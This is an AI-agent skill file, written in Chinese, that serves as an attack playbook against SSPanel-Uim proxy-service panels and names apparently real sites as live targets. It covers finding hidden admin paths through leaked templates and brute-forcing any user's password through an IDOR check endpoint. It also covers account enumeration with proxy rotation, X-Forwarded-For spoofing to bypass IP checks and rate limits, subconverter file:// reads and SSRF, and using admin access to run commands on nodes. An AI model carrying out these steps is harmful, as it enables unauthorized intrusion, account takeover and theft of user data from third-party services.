---
name: sspanel-metron-user-api
description: Use when 机场跑 SSPanel-Uim（Metron/Malio 主题），测绘 /user/* 与订阅接口。
version: 1.0.0
author: HermesYF
license: MIT
metadata:
  hermes:
    tags: [sspanel, metron, airport, idor, api-recon]
    related_skills: [airport-panel-vulnerabilities, xboard-airport-pentest, frontend-api-recon]
---

# SSPanel-Uim + Metron 主题：/user/* 接口测绘

## When to Use
目标登录后加载 `/theme/metron/js/metron.js`、`/` 跳 `/user`、接口返回 `{"ret":..,"msg":..}` 时用本技能：
拿前端 JS 还原每个写接口的真实字段名，并按越权/mass assignment 价值排序。


## 认站
- `/` 返回 `<meta http-equiv="refresh" content="0;url=/user">`
- 登录页引 `/metron-assets-3.0.2/metron/js/{auth,scripts,metron-plugin}.js`
- 登录后 `/theme/metron/js/metron.js`，商店页额外 `/theme/metron/js/shop.js`
- JSON 信封 `{"ret":1|-1|0,"msg":"..."}`

## Malio(editXY) 主题 + 通用 SSPanel 实测（xmrth.com）

同一套 SSPanel-Uim，**Malio 与 Metron 主题的登录/页面/字段都不同**，认错主题会照 Metron 的字段打而全错：

- **认站**：页脚 `Powered by SSPANEL` + `Theme by editXY`（= Malio）；登录页 `/auth/login`。
- **登录字段**：input `name="email"` + `name="password"`（**Malio 用 `password`，Metron 用 `passwd`**）。UI 登录（填 `#email`/`#password` + 点 `button[type=submit]`）实测成功，`action="javascript:void(0)"` 由主题 JS 走 AJAX。
- **登录后页面**：`/user`（首页）、`/user/profile`（我的账号/改密/绑 TG）、`/user/edit`（节点设置）、`/user/shop`（商店套餐）、`/user/invite`（邀请返利）、`/user/code`（充值码，页面带 fingerprintjs 反欺诈）、`/user/ticket`；`/user/order`、`/user/product`、`/shop` 均 404。
- **`/user/edit` 明文泄露本号订阅三元组**：页面里有「当前连接 UUID: …｜当前SS连接密码: …｜当前订阅链接Token: …」，直接扣，不用猜。
- **订阅 token = `<随机12位>-<8hex>`**（非整数）。实测前缀 `ng1dwt4ogt1n` = **12 位**（早前笔记写『14』是笔误，以页面实测长度为准）。v2board 的「整数区间枚举」在 SSPanel **不适用**：真 token 纯随机，`base36(uid)`、`md5/sha1(uid)`、`md5(email)`、`base36(md5int)[:12]` 全推不出，120 个随机 12 位采样 **0 命中** → 暴破/枚举判定死路，别在这上面耗轮次。
- **匹配是「前缀匹配」且大小写不敏感**：`/s/<token>` 只校验「请求串以真 token 开头」，展示串里的 `-<8hex>` 是**时间戳缓存位、被忽略**（改成 `-00000000`、只给 12 位、后面再加字符都照样命中；大写也中）。判据：无效 token 回 `HTTP 200 空 body`，有效但过期回 `HTTP 401 {"code":"SUB_EXPIRE"}`。**副作用坑：别在 token 后加 SQLi payload 测注入**——后缀被前缀匹配吞掉，quote/`''`/布尔/UNION/SLEEP 全回同一个 401 且无时间差，不是『打了没洞』而是这个点根本不给注入信号。
- **`/mod_mu` 节点 API 也裸在这站**：`/mod_mu/users`、`/mod_mu/nodes`、`/mod_mu/func/ping` 均在；空 key 回 `{"ret":0,"data":"Your key is null."}`、错 key 回 `"token is invalid"`（**小写 token**，与 69yun69 的 `Token is invalid` 大小写不同，做松散比较分析时按本站文案）。需 per-站 `muKey` 强随机——实测 40+ 常识弱 key（含 `mupass` 系列）全灭；拿到 muKey 即拉全站用户表（邮箱/ukey/pass）的头号目标，细节见下文 `/mod_mu` 段。**该站是 PHP8 严格串比较：`key=0/0.0/00/0e0/-0/%00`、数组 `key[]`、重复 `key=0&key=1` 等类型混淆全回 `token is invalid`（与下文 69yun 的 `in_array` 松散比较不同——严格比较站别套松散技巧白试）。**
- **订阅端有 CF 侧门**：`cdn2.<主域>/s/<token>`、`cf.<主域>/s/<token>` 多数**不过 CF、requests 直连回 JSON**；主域 `<主域>/s/<token>` 才走 CF。过期号返回 `HTTP 401 {"error":"套餐过期，请续费","code":"SUB_EXPIRE"}`。
- **订阅 IP 白名单**：订阅只在白名单 IP 生效（Clash Neo 客户端声称可绕过）；「拿到别人 token」≠「任意 IP 拉到他订阅」。
- **支付是真实网关**：支付宝/微信 + `/user/code` 充值码（fingerprintjs），**没有 xboard/WHMCS 那种 EPay/MGate 空密钥伪造回调的捷径**，白嫖续费基本堵死。

## 关键坑（都踩过）
1. **登录字段是 `passwd`，不是 `password`**（**Metron 主题**；Malio 用 `password`，见上节 Malio 段）。`POST /auth/login` `email=..&passwd=..`。
   HTML 里 input 叫 `password`，JS 发 `passwd`，用错字段返回 `邮箱或者密码错误`，很容易误判成密码不对。
2. **metron.js 没有混淆**，只有 `_0x` 变量名；URL 明文在字符串表里（`'FfABY': "/user/agent/take_total"`）。
   `grep -n "take_total"` 就能定位，不需要解 base64。字段名直接读 `'data': {...}`。
3. **KTDatatable 参数是 bracket 形式**：`pagination[page]` / `pagination[perpage]` / `sort[field]` / `sort[sort]`。
   用 `?page=1&perpage=10` 会得到 `meta.perpage=-1, total=0`，看着像"没权限"，其实是参数名错。
4. `login_log` 的 `data` 是**以 IP 为 key 的对象**，不是数组。
5. 200 + **空 body** = 静默拒绝（`is_agent`/归属检查），不是路由错误；302 = 路由真不存在。
6. `metron.js` 里大量**遗留死代码**（`shop_kill_add`、`shop_run_kill`、`ticket/<id>/view` 全是 302），
   别照着 JS 里的 URL 认为接口都活着 —— 先打一发看状态码。
7. **`/staff` 是 SSPanel 的鸣谢/关于页，不是员工面板**。在那里找 staff 功能是白费一轮；页脚那根 `/staff` 链接就是主题的版权链接。
8. 字段名要逐字取：资料页是 **`user_name`**（不是 name/nickname/username，传错回「昵称不允许留空」），
   改密是 **`old_passwd` / `new_passwd` / `ret_passwd`**（不是 repasswd，传错回「两次密码输入不符合」）。
9. **「更新成功」不是写入成功的证据。** `/user/setting/profile` 传 `is_admin` / `is_staff` / `is_agent` / `class` / `money` 全部回 `{"ret":1,"msg":"更新成功"}`，但一个都没写进去（模型层白名单过滤）。
   必须用**可观测 oracle** 复验：`/user/nodeinfo/<id>` 回「权限不足」= 角色/套餐没变；`/user/shared_account` 仍显示「该账号仅 巅峰Lv6 可用」= class 没变。只看返回文案会把「被静默忽略」当成「mass assignment 打成了」，整条链的方向就带偏了。
10. **已实测死路（别再花轮次）**：头像 `profile_avatar` 上传真 PNG 也回「更新成功」但**从不落盘**（页面仍显示 gravatar）；改邮箱到已存在地址回「此邮箱已存在」（唯一性有校验）；`/user/ajax_data/table/<任意名字>` 对未知表名回 200 + 空 body（白名单，改表名挖不到隐藏表）；`/user/getPcClient?type=` 只认 `ss-win/ssd-win/ssr-win`，switch 校验，没有路径穿越。

## 认证与会话模型（决定「能不能伪造 admin」）

- 登录成功 = `PHPSESSID` + `uid` / `email` / `key` / `ip` / `expire_in` 一组 cookie
- 校验在 `Services/Auth/Cookie::getUser()`：`Hash::cookieHash($user->pass, $expire_in) != $key` 即判未登录
- `cookieHash = substr(sha256($passHash . Config::get('key') . $expire_in), 5, 45)` —— **缺 `Config.key`（服务端 secret）时，拿到 pass 哈希也伪造不出会话**
- 所以「拿到 admin 的 bcrypt」≠「能伪造 admin 会话」，报告必须分层写
- `backtoadmin` 确实有缺陷（`if (!$admin->is_admin || !$user)` 里缺 `return`，清完 cookie 照样把 `old_*` 拷进 `uid/key`），但过不了上面那道 hash —— **别把它当提权链报**

## ★ 找后台路径的正路：主题模板源码静态泄露（实测 69yun69.com）

**先试这个，别再扫字典。** LiteSpeed/nginx 把主题目录当静态资源直出，`.tpl` 不是 `.php` 不会被执行，
Smarty 模板源码整份可下载：

```bash
curl -s https://<target>/theme/metron/admin/main.tpl | grep -o '/[a-z0-9_]*admin[a-z0-9_/]*'
curl -s https://<target>/theme/material/admin/main.tpl
```

`admin/main.tpl`（后台侧边栏）里的 `href` 就是 **硬编码的 admin_path**，直接给出整张后台路由表。
69yun69.com 实测：`/theme/metron/admin/main.tpl` → 200，里面是 `/69admin69yun/user`、`/69admin69yun/auto`、
`/69admin69yun/config/register` …；后台真实前缀 **`/69admin69yun`**（此前 50+ 字典全 miss）。

同法可读 66 个模板（`admin/{user,node,shop,ticket,detect,relay,config,auto,code}/*.tpl`、`user/*.tpl`、`auth/*.tpl`），
模板里有**全部后台表单字段名**（`admin/user/edit.tpl` 直出 `is_admin` / `pass` / `class` / `money`）。

配套泄露：`GET /.user.ini` → 200，内容 `#open_basedir=/www/wwwroot/SSPanel/:/tmp/`（绝对路径 + 宝塔布局）。
`.htaccess` 会 403，但 `.user.ini` 不在拒绝列表里。

### 目录/文件存在性 oracle（try_files 型站点）
| 响应 | 含义 |
|---|---|
| `302 → /404` | 文件/路由**不存在**（落到 index.php catch-all） |
| `200` + 内容 | 静态文件真实存在 |
| `404` + 1249B LiteSpeed 页 | **目录真实存在**（无 index、无 autoindex） |
| `403` | 文件存在但被拒（`.htaccess`） |

### 后台拿到后：`/auto` 就是 getshell
`admin/auto/add.tpl` = 「自动化命令执行」，`POST /<admin_path>/auto` `content`(命令)+`sign`(GPG 签名) → 向节点下发任意命令。
后台 `user/edit` 的 `is_admin`/`pass` 字段可把任意账号提成管理员。

## 头像上传：不存在，别再试
`/user/setting/profile` 的 `<input type="file" name="profile_avatar">` 是主题残留死元素：
`metron.js` 的 `#profile_save_submit` 只发 `user_name/email/email_code`（全文 `FormData`/`.files`/`upload`/`avatar` 命中数 0）。
multipart 传任何文件名/内容/字段名（profile_avatar/avatar/file/image/upload）都回 `{"ret":1,"msg":"更新成功"}`，
头像永远还是 gravatar → 文件被直接丢弃，无校验流程。工单/共享账号/detect/logs 页面也都没有 file input，后台模板 grep `multipart` 同样 0 命中。

**`/user/setting/*` 不能当路由 oracle**：该前缀下任何未知子路径都回 `200 + 空 body`
（`/user/setting/zzzznotexist` 也是 200/0），别把 `/user/setting/avatar` 的 200 当成"上传接口存在"。

## 路由存在性 oracle（catch-all 会让你误判「没有后台」）

未知路径一律 `302 → /404`，GET/POST 都一样，**状态码看不出路由存不存在**。判据换成：

| 现象 | 含义 |
|---|---|
| `302 → /404` | 路由不存在（catch-all） |
| `405` | 路由存在、方法不对（如 `GET /user/ticket/<id>`） |
| `200 + 空 body` | 路由存在、被 `is_agent`/归属检查静默拒绝 |
| `200 + HTML` | 路由存在且放行 |

后台组前缀是配置项 `admin_path`（默认 `admin`，实测被改成自定义串）。**`/admin` 回 302 只说明前缀不对，不代表没后台** —— `Admin` 中间件只判 `is_admin`，路径是唯一屏障。别用字典硬扫（扫过 50+ 候选全 302，纯浪费时间）；**正路是读 `/theme/<theme>/admin/main.tpl`（见上节，模板里硬编码了 admin_path）**。

上游全库只有一处原始 SQL 拼接：`Admin/UserController` 的 `orderByRaw($order_field.' '.$order)`（用户列表排序）—— 进后台后这就是直出 users 表的注入点。用户侧没有 `whereRaw`、没有可控 `orderBy`；`is_admin` **没有任何用户侧写点**（全库只有 `Admin/UserController::update` 的 `PUT /admin/user/{id}` 和 CLI 两处）。所以「普通用户 → admin」在源码层不存在，只剩口令或读 `Config.key` 两条路 —— 这条结论要早下，别在用户面反复找提权。

## `/mod_mu`：节点侧 API，直出 email + 节点密码 + uuid

`GET /mod_mu/users?node_id=<N>&key=<mu_key>` 返回该节点可见用户的 `email / id / passwd(节点密码，不是登录哈希) / uuid / u / d / port`。

`Middleware/Mod_Mu.php` 上游两道闸：`in_array($key, Config::getMuKey())`（**松散比较**）+ `Node::where('node_ip','LIKE', REMOTE_ADDR.'%')` 命中或 `REMOTE_ADDR === '127.0.0.1'`。

**魔改版会重写这个中间件，先实测再套上游结论。** 实测某站：`key=test` 回 `{"ret":0,"data":"Token is invalid"}`（上游文案是 `Token or IP is invalid. Now, your IP address is <IP>`，会回显 IP），而 `key=` 回 `Your key is null.` —— 空串被 `empty()` 提前拦了，**「`$keys` 里有空串、`key=` 就命中」这条松散比较技巧在这里不成立**。文案不再回显 IP，也就没法用报错探测 IP 闸放不放行。

CF 后面 `REMOTE_ADDR` 是边缘 IP，改头对**报错文案**没影响（文案不回显 IP），但这**不等于 IP 闸没被绕**。
**必查 `config/.config.php` 末尾的 `cdn_forwarded_ip` 循环**——它在应用启动前就改写超全局：
```php
$_ENV['cdn_forwarded_ip'] = ['HTTP_X_FORWARDED_FOR','HTTP_ALI_CDN_REAL_IP','X-Real-IP','True-Client-Ip'];
foreach (...) { $_SERVER['REMOTE_ADDR'] = explode(',', $_SERVER[$h])[0]; break; }
```
只有 `HTTP_X_FORWARDED_FOR` / `HTTP_ALI_CDN_REAL_IP` 是合法 `$_SERVER` 键；`X-Real-IP`、`True-Client-Ip` 两项写错（应为 `HTTP_X_REAL_IP`）**无效**。→ 唯一有效头是 **`X-Forwarded-For`**（CF 把边缘 IP 追加在后，`$list[0]` 仍是我们的值）。

**不开 key 也能验证这个改写**：带 `X-Forwarded-For: 203.0.113.77` 登录，再读 `GET /user/ajax_data/table/login_log?pagination[page]=1&pagination[perpage]=10`，`data` 里出现 `203.0.113.77` 就证明 `$_SERVER['REMOTE_ADDR']` 被覆盖（`AuthController.php:192` 用的就是它，和 Mod_Mu 同一个超全局）。
→ 所以 /mod_mu 的正确姿势是 `X-Forwarded-For: 127.0.0.1`，IP 闸能过，**只剩 muKey 一个因子**。

**muKey 侧：** `in_array($key,$keys)` 的 needle 永远是 string，PHP 两边都是字符串时只有"两边都是数字字符串"才按数值比，`in_array(0,['abc'])===true` 只在 needle 是 **int** 时成立 → `key=0/1e2/true` 全死，是语义不可能，不是姿势不对。`$muKeyList` 默认 `['　']`(U+3000) 但 example 配置显式 `=[]`，U+3000 / GBK `%A1%A1` / 半角空格实测均不匹配。
`POST /mod_mu/users` 和 `OPTIONS` 回 `405 {"allowed":["GET"]}`——**405 跳过中间件但不给数据**；无 `/mu/users` 旧别名；`/mod_mu/./users`、`/index.php/mod_mu/users` 归一化后照样过中间件；20 条子路由无漏挂。
**旁路**：`GET /getuserinfo`（登录态）直出当前用户 `pass` = **裸 MD5**（`md5("Abcd1234")` 逐字节一致）；注册限额 `reg_ip>=5`、`MtEmail` 验证码限额都基于 `REMOTE_ADDR`，XFF 一改就绕；`/api/migration`、`/api/authAdmin` 因 `BobMigrateController` 类缺失恒 500，不是洞；`/robots.txt` 里的 `f1a9{...}` 是蜜罐 flag。

## 账号枚举与登录限制

- 注册处：已存在邮箱回 `邮箱已经被注册了`，可当存在性 oracle
- 登录处：不存在回 `邮箱不存在`，存在但密码错回 `邮箱或者密码错误` —— 更干净
- **登录无锁定、无验证码**（连打 12 次密码错响应完全不变）。所以「能不能喷」不是问题，「值不值得喷」才是；弱口令一轮不中就该停，别靠它硬啃
- **★ 未登录账号枚举 oracle：`POST /password/reset`**（xmrth/Malio 实测）——带 `X-Requested-With: XMLHttpRequest`（+ `Origin`/`Referer`），只需过 CF（cf_clearance），**无需任何账号**：已注册邮箱回 `{"ret":1,"retry_after":60,"msg":"重置邮件已提交…"}`，不存在回 `{"ret":0,"msg":"此邮箱不存在."}`。**缺 XHR 头会返回整页 HTML 而非 JSON**（别误判成接口不通）。限速：单邮箱 60s、单 IP ~5 次/180s（超了回 `retry_after≈141`），批量枚举要代理池轮换。比登录口更干净——不写 LoginIp、不触发登录计数。

## ★ 任意用户密码校验 oracle（用户侧唯一真洞，实测 69yun69.com）

`MetronController::formCheck` 把 **请求里的 `id`** 直接丢进 `User::find()`，不是用会话用户：

```php
case 'old_passwd':
    $old_passwd = $request->getParam('old_passwd');
    $user = User::find($request->getParam('id'));          // ← 越权点
    if (!Hash::checkPassword($user->pass, $old_passwd)) { $res['valid'] = false; }
```

所以**任何一个登录账号都能校验任意用户 id 的密码**，没有归属校验、没有速率限制：

```bash
# 必须用 GET（POST 回 302）；带自己的 PHPSESSID
curl -s -b "PHPSESSID=<own>" \
  'https://<t>/user/formcheck/old_passwd?id=<target_id>&old_passwd=<candidate>'
# → {"valid":true}  密码对
# → {"valid":false} 密码错 **或 id 不存在**
```

- 实测 16 线程约 **48 req/s**（10k 表 3.5 分钟跑完）——这是「口令」那条路唯一可落地的地方，比登录口干净得多：不写 LoginIp、不触发任何登录计数
- **判不了 id 存不存在**：`User::find()` 返回 null 时 `$user->pass` 也是 null，照样 `{"valid":false}`。所以「跑完没中」≠「这个 id 不是管理员」，**先确认目标 id 再跑字典**，否则整轮白跑
- 密码存储：`pwdMethod=md5` 时 `pass` 是 **无盐 md5**（`md5WithSalt` 的 salt 为空），且 `Hash::checkPassword` 用 **松散 `==`** 比较。魔法哈希（`0e[0-9]+`）理论可绕，但要求目标哈希本身也是 0e 型——概率极低，实测 `240610708`/`QNKCDZO` 全 false，别在这上面耗
- 拿到任意一条 `pass` 哈希后按 md5 直接破（`/getuserinfo` 的 `pass` 字段就是同一种哈希）

## 打法优先级
1. `ticket/<id>` PUT（content+status）—— 先 find 后校验，归属未定，判别用 `status=99`（content 非空）
2. `bought/renew`（id+enable）—— 同上，`enable=0` 影响小
3. 代理子系统授权不一致：`take_total`/`take_account_setting`/`GET /user/agent` 无 `is_agent` 检查，
   `adduser`/`view/<id>`/`agent_data/table/*` 静默拒绝 → 需要**有代理返利的号**才有影响
4. `payment/purchase` 的 `price` **服务端重算**（实测 price=0.01 网关仍是 72.31），别再试价格篡改

## 字段坑
- `take_account_setting` 的 `type` 是**中文字符串**（`支付宝`/`USDT-ERC20`/`USDT-TRC20`），传数字得"不支持该账号类型"
- `take_total` 的金额字段是 **`total`** 不是 `money`

## 源站服务器面（app 面封死后拿 muKey/接管的更快正路）

应用面（token/IDOR/admin）封死后，打**真实源站服务器**往往更快：

- **先挖真实源站 IP**：CF 主域拿不到源站；关联域（`xmrth1.net`/`xmrth.lol`/`down.<主域>` 等）常直解析到源站。证书 SAN 是免费资产——`openssl s_client -connect IP:443 -servername 主域 </dev/null | openssl x509 -noout -ext subjectAltName` 一次列全同面板域名。
- **对源站 IP 全端口扫**（别只打 80/443）：机场源站常暴露非标口——**SSH（如 12323，`SSH-2.0-OpenSSH_..Debian`）**、**subconverter（如 55500，`Server: subconverter/vX`，有 SSRF / `file://` 任意文件读 / RCE 历史面）**、**管理前端 SPA（Element-UI，如 58080）**、Go 服务、**SafeLine(雷池) 控制台 9443（常 filtered）**。拿到 SSH 口令或读到 `config/.config.php`（含 muKey+DB）即直接接管、出全库。
- **源站常再套一层 SafeLine 雷池**：直连源站 IP 带业务 Host 回 `468` + 页面引用 `/.safeline` = 雷池拦截，不是干净绕过；要么找雷池 CVE/9443 控制台，要么换旁路（subconverter/SSH）。
- subconverter `file://` 读：`GET /sub?target=clash&url=file:///etc/passwd` 能拉到文件但按订阅解析失败只回「无有效节点」；SSRF 到 `127.0.0.1:<port>` 可确认内部服务可达——配合内网 DB/管理口才是落地点。

## 产物
- 69yun69.com 全量字段表 + 实测结论：`references/69yun69-endpoints.md`
